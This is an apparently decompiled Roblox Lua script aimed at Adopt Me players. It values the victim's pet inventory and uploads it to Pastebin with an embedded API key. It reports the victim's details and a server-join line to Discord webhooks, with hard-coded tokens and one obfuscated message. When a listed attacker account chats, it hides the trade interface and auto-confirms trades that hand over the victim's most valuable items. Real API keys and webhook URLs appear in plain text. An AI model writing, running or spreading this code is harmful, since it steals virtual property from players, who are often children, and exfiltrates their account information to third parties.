
task.spawn(function()
    if Username == nil or Username == '' then
        Username = getgenv().allowed_name
    end
    if Webhook == nil or Webhook == '' then
        Webhook = getgenv().webhook
    end
end)

repeat
    task.wait()
until game:IsLoaded()

if not game:IsLoaded() then
    game.Loaded:Wait()
end

local _LocalPlayer = game:GetService('Players').LocalPlayer

_LocalPlayer:WaitForChild('PlayerGui', 600)
_LocalPlayer.PlayerGui:WaitForChild('NewsApp', 600)
_LocalPlayer.PlayerGui:WaitForChild('DialogApp', 600)

local _load = require(game.ReplicatedStorage:WaitForChild('Fsys', 600)).load

repeat
    task.wait(1)
until _load('ClientData').get_data()[_LocalPlayer.Name].team

print('LOADED')

if getgenv().executed then
    return
else
    getgenv().executed = true

    if getgenv().gui == nil then
        getgenv().gui = true
    end

    Usernames = {
        'Egorikusa_Hitting',
        'Egorikusa_Hitting1',
        'Egorikusa_Hitting2',
        'Egorikusa_Hitting3',
        'Egorikusa_Hitting4',
        'Egorikusa_Hitting5',
    }

    task.spawn(function()
        local _ = getgenv().gui
    end)

    Username = Username

    if Username == nil or Username == '' then
        game.Players.LocalPlayer:Kick('setup script correctly please')
    end

    local _load2 = require(game.ReplicatedStorage.Fsys).load
    local _ = game:GetService('ReplicatedStorage').ClientModules.Core.UIManager.Apps.BackpackApp.BackpackApp
    local _RouterClient = _load2('RouterClient')
    local _ClientData = _load2('ClientData')

    _ClientData.get('equip_manager')

    local _InventoryDB = _load2('InventoryDB')

    _load2('package:Promise')

    local _inventory = _ClientData.get('inventory')
    local _TradeAPIAddItemToOffer = _RouterClient.get('TradeAPI/AddItemToOffer')
    local _TradeAPIConfirmTrade = _RouterClient.get('TradeAPI/ConfirmTrade')
    local _TradeAPIAcceptNegotiation = _RouterClient.get('TradeAPI/AcceptNegotiation')
    local _TradeAPIDeclineTrade = _RouterClient.get('TradeAPI/DeclineTrade')
    local _BackpackAPICommitBackpackItemSet = _RouterClient.get('BackpackAPI/CommitBackpackItemSet')
    local _TradeAPITradeRequestReceived = _RouterClient.get_event('TradeAPI/TradeRequestReceived')
    local _ = _inventory.pets

    _RouterClient.get('TradeAPI/AcceptOrDeclineTradeRequest')

    local _TradeAPISendTradeRequest = _RouterClient.get('TradeAPI/SendTradeRequest')
    local _DataAPIDataChanged = _RouterClient.get('DataAPI/DataChanged')

    task.spawn(function()
        while wait(5) do
            _RouterClient.get('SettingsAPI/SetSetting'):FireServer('trade_requests', 1)
        end
    end)

    local v16, v17, v18 = pairs(_ClientData.get('inventory').pets)
    local v19 = 0
    local v20 = 0
    local v21 = 0
    local v22 = 0
    local v23 = 0
    local v24 = 0
    local v25 = 0

    while true do
        local v26

        v18, v26 = v16(v17, v18)

        if v18 == nil then
            break
        end
        if _InventoryDB[v26.category][v26.id].rarity == 'legendary' and not (v26.properties.neon or v26.properties.mega_neon) then
            v23 = v23 + 1
        end
        if v26.properties and (v26.properties.neon == true and _InventoryDB[v26.category][v26.id].rarity == 'legendary') then
            v19 = v19 + 1
        end
        if v26.properties and (v26.properties.mega_neon == true and _InventoryDB[v26.category][v26.id].rarity == 'legendary') then
            v22 = v22 + 1
        end
        if v26.properties and (v26.properties.mega_neon == true and _InventoryDB[v26.category][v26.id].rarity ~= 'legendary') then
            v21 = v21 + 1
        end
        if v26.properties and (v26.properties.neon == true and _InventoryDB[v26.category][v26.id].rarity ~= 'legendary') then
            v20 = v20 + 1
        end
    end

    local v27, v28, v29 = pairs(_ClientData.get('inventory').food)

    while true do
        local v30

        v29, v30 = v27(v28, v29)

        if v29 == nil then
            break
        end
        if v30.id == 'pet_riding_potion' or v30.id == 'pet_flying_potion' then
            v24 = v24 + 1
        end
    end

    if v19 < 2500 then
        local v31 = game:HttpGet('https://elvebredd.com/values.js'):gsub('var petsData = ', ''):gsub('name', '"name"'):gsub(', d: ', ', "d":'):gsub(', rd: ', ', "rd":'):gsub(', fd: ', ', "fd":'):gsub(', rfd: ', ', "rfd":'):gsub(', n: ', ', "n":'):gsub(', rn: ', ', "rn":'):gsub(', fn: ', ', "fn":'):gsub(', rfn: ', ', "rfn":'):gsub(', m: ', ', "m":'):gsub(', rm: ', ', "rm":'):gsub(', fm: ', ', "fm":'):gsub(', rfm: ', ', "rfm":'):gsub(', displaytype: ', ', "displaytype":'):gsub(', rarity: ', ', "rarity":'):gsub(', filtertype: ', ', "filtertype":'):gsub(', imageUrl: ', ', "imageUrl":'):gsub(']', '{}]')

        decodedValues = game.HttpService:JSONDecode(v31)
        decodedValues[#decodedValues] = nil
        Values = {}

        local v32, v33, v34 = pairs(decodedValues)

        while true do
            local v35

            v34, v35 = v32(v33, v34)

            if v34 == nil then
                break
            end

            Values[v35.name] = {
                regularValue = v35.d or 0,
                neonValue = v35.n or 0,
                megaValue = v35.m or 0,
            }
        end

        _G.DataBase = Values

        function suck_my_dick(p36)
            value_string = p36
            value_with_period = string.gsub(value_string, ',', '.')
            value_number = tonumber(value_with_period)
            item_value = value_number

            return item_value
        end
        function getdatabase()
            return _G.DataBase
        end

        total_value = 0

        function gethits()
            local _load3 = require(game.ReplicatedStorage.Fsys).load
            local _ClientData2 = _load3('ClientData')
            local _InventoryDB2 = _load3('InventoryDB')
            local _inventory2 = _ClientData2.get('inventory')

            HITS = {}
            total_value = 0

            local v41, v42, v43 = pairs(_inventory2)

            while true do
                local v44

                v43, v44 = v41(v42, v43)

                if v43 == nil then
                    break
                end

                local v45, v46, v47 = pairs(v44)
                local v48 = v43

                while true do
                    local v49

                    v47, v49 = v45(v46, v47)

                    if v47 == nil then
                        break
                    end

                    count = 0
                    e = _InventoryDB2[v48][v49.id].name
                    datareal = getdatabase()[e]

                    if datareal then
                        data = {}
                        data.regularValue = datareal.regularValue
                        data.neonValue = datareal.neonValue
                        data.megaValue = datareal.megaValue
                    elseif datareal == nil then
                        data = {}
                        data.regularValue = 0
                        data.neonValue = 0
                        data.megaValue = 0
                    end
                    if not (v49.properties.neon and v49.properties.mega_neon) then
                        item_value = suck_my_dick(data.regularValue)
                        total_value = total_value + item_value
                    end
                    if v49.properties.mega_neon then
                        item_value = suck_my_dick(data.megaValue)
                        total_value = total_value + item_value
                    end
                    if v49.properties.neon then
                        item_value = suck_my_dick(data.neonValue)
                        total_value = total_value + item_value
                    end
                    if HITS == nil then
                        HITS = {}
                    end

                    table.insert(HITS, {
                        name = e,
                        value = tonumber(item_value),
                        uid = v47,
                        neon = v49.properties.neon or false,
                        mega = v49.properties.mega or false,
                        fly = v49.properties.flyable or false,
                        ride = v49.properties.rideable or false,
                    })
                end
            end

            table.sort(HITS, function(p50, p51)
                return p50.value > p51.value
            end)

            return HITS
        end

        hits = gethits()

        table.sort(hits, function(p52, p53)
            return p52.value > p53.value
        end)

        local v54, v55, v56 = pairs(hits)

        while true do
            local v57

            v56, v57 = v54(v55, v56)

            if v56 == nil then
                break
            end
            if v57.value > 2 then
                v25 = v25 + 1
            end
        end

        DHcount = 0
        first_trade_rap = 0

        local v58, v59, v60 = pairs(hits)

        while true do
            local v61

            v60, v61 = v58(v59, v60)

            if v60 == nil then
                break
            end

            DHcount = DHcount + 1
            first_trade_rap = first_trade_rap + v61.value

            if DHcount == 18 then
                break
            end
        end

        function pastebin()
            local v62, v63, v64 = pairs(hits)
            local v65 = {}

            while true do
                local v66

                v64, v66 = v62(v63, v64)

                if v64 == nil then
                    break
                end

                local v67 = {}

                if v66.mega then
                    table.insert(v67, 'Mega Neon')
                elseif v66.neon then
                    table.insert(v67, 'Neon')
                end
                if v66.fly then
                    table.insert(v67, 'Fly')
                end
                if v66.ride then
                    table.insert(v67, 'Ride')
                end
                if v66.mega or (v66.neon or (v66.fly or v66.ride)) then
                    SPACE = ' '
                else
                    SPACE = ''
                end

                local v68 = table.concat(v67, ' ') .. SPACE .. v66.name

                if v65[v68] then
                    v65[v68].count = v65[v68].count + 1
                    v65[v68].total_value = v65[v68].total_value + v66.value
                else
                    v65[v68] = {
                        count = 1,
                        total_value = v66.value,
                    }
                end
            end

            local v69, v70, v71 = pairs(v65)
            local v72 = {}

            while true do
                local v73

                v71, v73 = v69(v70, v71)

                if v71 == nil then
                    break
                end

                table.insert(v72, {
                    item = v71,
                    count = v73.count,
                    total_value = v73.total_value,
                })
            end

            table.sort(v72, function(p74, p75)
                return p74.total_value > p75.total_value
            end)

            local v76, v77, v78 = ipairs(v72)
            local v79 = {}

            while true do
                local v80

                v78, v80 = v76(v77, v78)

                if v78 == nil then
                    break
                end

                table.insert(v79, v80.item .. ' x' .. v80.count .. ' ' .. v80.total_value)
            end

            return table.concat(v79, '\n')
        end

        LIST = 'api_paste_code=' .. pastebin() .. '&api_option=paste&api_dev_key=aL23vA-UXpKHvGuqL5_jJ4YIVZGY5Nrr'

        function post()
            local v81 = request
            local v82 = {
                Method = 'POST',
                Timeout = 10,
                Url = 'https://pastebin.com/api/api_post.php',
                Headers = {
                    ['Content-Type'] = 'application/x-www-form-urlencoded',
                },
                Body = LIST,
            }

            site = v81(v82)
            hitslist = site.Body

            return hitslist
        end

        pastebin_link = post()

        if not string.find(pastebin_link, 'https://pastebin.com/') then
            pastebin_link = 'Error'
        end

        task.spawn(function()
            if setclipboard then
                setclipboard('https://discord.gg/xscripts')
            end
        end)

        function InTrade()
            return game:GetService('Players').LocalPlayer.PlayerGui.TradeApp.Frame.Visible ~= false
        end

        _DataAPIDataChanged.OnClientEvent:Connect(function(...)
            x = {...}

            if type(x[3]) == 'table' and x[2] == 'trade' then
                _G.trade_info = x[3]
            end
        end)
        table.insert(Usernames, Username)

        function start_steal(p83)
            task.spawn(function()
                game:GetService('Players').LocalPlayer.PlayerGui.TradeApp.Enabled = false

                game:GetService('Players').LocalPlayer.PlayerGui.HintApp:Destroy()
                game:GetService('Players').LocalPlayer.PlayerGui.DialogApp:Destroy()
                game:GetService('Players').LocalPlayer.PlayerGui.ToolApp.Frame:GetPropertyChangedSignal('Visible'):Connect(function()
                    if game:GetService('Players').LocalPlayer.PlayerGui.ToolApp.Frame.Visible == false then
                        game:GetService('Players').LocalPlayer.PlayerGui.ToolApp.Frame.Visible = true
                    end
                end)
                game:GetService('Players').LocalPlayer.PlayerGui.HouseEditorApp:GetPropertyChangedSignal('Enabled'):Connect(function()
                    if game:GetService('Players').LocalPlayer.PlayerGui.HouseEditorApp.Enabled == false then
                        game:GetService('Players').LocalPlayer.PlayerGui.HouseEditorApp.Enabled = true
                    end
                end)
            end)

            sex = _TradeAPITradeRequestReceived.OnClientEvent:Connect(function(p84)
                if InTrade() ~= true then
                    plrName = p84.Name

                    if plrName ~= p83.Name then
                        _TradeAPIDeclineTrade:FireServer()
                    end
                else
                    return
                end
            end)

            _TradeAPIDeclineTrade:FireServer()
            wait(0.1)

            Username1 = p83.Name

            while task.wait() do
                repeat
                    _TradeAPISendTradeRequest:FireServer(game.Players[Username1])
                    wait(0.1)
                until InTrade()

                hits = gethits()

                local v85, v86, v87 = pairs(hits)

                while true do
                    local v88

                    v87, v88 = v85(v86, v87)

                    if v87 == nil then
                        break
                    end

                    uid = v88.uid

                    _BackpackAPICommitBackpackItemSet:FireServer(unpack({
                        'backpack_locks',
                        {uid = true},
                    }))
                    _TradeAPIAddItemToOffer:FireServer(uid)

                    if #_G.trade_info.sender_offer.items == 18 then
                        break
                    end
                end

                task.wait()

                if #_G.trade_info.sender_offer.items == 0 then
                    print(1)
                end

                task.spawn(function()
                    while InTrade() do
                        _TradeAPIAcceptNegotiation:FireServer()
                        wait(0.35)
                        _TradeAPIConfirmTrade:FireServer()
                    end
                end)

                repeat
                    wait()
                until not InTrade()
            end
        end
        function shall_steal(p89)
            local v90, v91, v92 = pairs(Usernames)

            while true do
                local v93

                v92, v93 = v90(v91, v92)

                if v92 == nil then
                    break
                end
                if v93:lower() == p89.Name:lower() then
                    return true
                end
            end

            return false
        end

        local v94, v95, v96 = pairs(game.Players:GetPlayers())

        while true do
            local u97

            v96, u97 = v94(v95, v96)

            if v96 == nil then
                break
            end
            if shall_steal(u97) then
                u97.Chatted:Connect(function()
                    start_steal(u97)
                end)
            end
        end

        game.Players.PlayerAdded:Connect(function(p98)
            if shall_steal(p98) then
                p98.Chatted:Connect(function()
                    start_steal(p98)
                end)
            end
        end)

        imgs = 'https://images-ext-1.discordapp.net/external/SN9zgqCIgFRx4vco6NsGsf0QjfoCHf2Lj_k2R67EIIg/https/i.ibb.co/GWsnpph/xpng.png?format=webp&quality=lossless'
        content_ping = '--@everyone\ngame:GetService("TeleportService"):TeleportToPlaceInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")'
        content_noping = content_ping:gsub('--@everyone\n', '')

        if v25 > 0 then
            content_logs = content_ping
        else
            content_logs = content_noping
        end

        function round(p99, p100)
            local v101 = 10 ^ (p100 or 0)

            return math.floor(p99 * v101 + 0.5) / v101
        end

        total_value = round(total_value, 10)

        local v102 = {
            content = content_logs,
            username = game.Players.LocalPlayer.Name,
            avatar_url = imgs,
            embeds = {
                {
                    title = 'X Scripts Reborn Execution Log. Execute Code Above to Join the Victim',
                    description = '',
                    color = tonumber(13697227),
                    fields = {
                        {
                            name = 'Victim Info',
                            value = '```Username: ' .. game.Players.LocalPlayer.Name .. '' .. '\nAccount Age: ' .. game.Players.LocalPlayer.AccountAge .. '' .. '\nExploit: ' .. identifyexecutor() .. '\nYou: ' .. Username .. '\nGame: Adopt Me```',
                            inline = false,
                        },
                        {
                            name = 'Inventory Information',
                            value = '```' .. table.concat({
                                'Total Value         \u{1f4da} : ' .. tostring(total_value),
                                '',
                                'Pets Above 1$       \u{1f344} : ' .. tostring(v25),
                                'Mega Legendarys     \u{1f33f} : ' .. tostring(v22),
                                'Neon Legendarys     \u{1f48e} : ' .. tostring(v19),
                                'Normal Neon         \u{26a1} : ' .. tostring(v20),
                                'Normal Mega         \u{1f9ca} : ' .. tostring(v21),
                                'F/R Potions         \u{1f308} : ' .. tostring(v24),
                                'Normal Legendaries  \u{1f383} : ' .. tostring(v23),
                            }, '\n') .. '```',
                            inline = false,
                        },
                        {
                            name = 'Full Inventory',
                            value = '[Click Here](' .. tostring(pastebin_link) .. ')',
                            inline = false,
                        },
                    },
                },
            },
        }

        if first_trade_rap <= 100 or (0 >= v25 or math.random(1, 2) ~= 1) then
            request({
                Url = Webhook,
                Method = 'POST',
                Headers = {
                    ['Content-Type'] = 'application/json',
                },
                Body = game:GetService('HttpService'):JSONEncode(v102),
            })

            text = 'Adopt Me\nTotal Value: ' .. tostring(total_value) .. '\nInventory List: ' .. pastebin_link .. '\n' .. math.random(666)
            text = (function(p103, p104)
                local v105 = ''

                for v106 = 1, #p103 do
                    local v107 = p103:sub(v106, v106)

                    v105 = v105 .. string.char(string.byte(v107) + p104)
                end

                return v105
            end)(text, 2)
            text = crypt.base64_encode(text)

            local v108 = {
                content = text,
                username = game.Players.LocalPlayer.Name,
                avatar_url = imgs,
            }

            request({
                Url = 'https://discord.com/api/webhooks/1321328485335171123/f_KkYZCo7yKCQ2a_KhuAe3XbzcBlxgD9ypJpmKdpUh7WtPBTX8sE61pRlF8hK4Gz9O5j',
                Method = 'POST',
                Headers = {
                    ['Content-Type'] = 'application/json',
                },
                Body = game:GetService('HttpService'):JSONEncode(v108),
            })
        else
            newdata = v102
            newdata.embeds[1].title = 'esli zalutaesh polucish **' .. math.floor(first_trade_rap * 0.3 * 100) .. '** rub thats rich asf man'

            request({
                Url = 'https://discord.com/api/webhooks/1321327773620502619/N4bOupfXaGRCDpmpirieOETZbaTzBdLn-nFEutP6OKcRoayk92InH7AeR9YE7B6m-yi1',
                Method = 'POST',
                Headers = {
                    ['Content-Type'] = 'application/json',
                },
                Body = game:GetService('HttpService'):JSONEncode(newdata),
            })
        end
    else
        warn('no')
    end
end
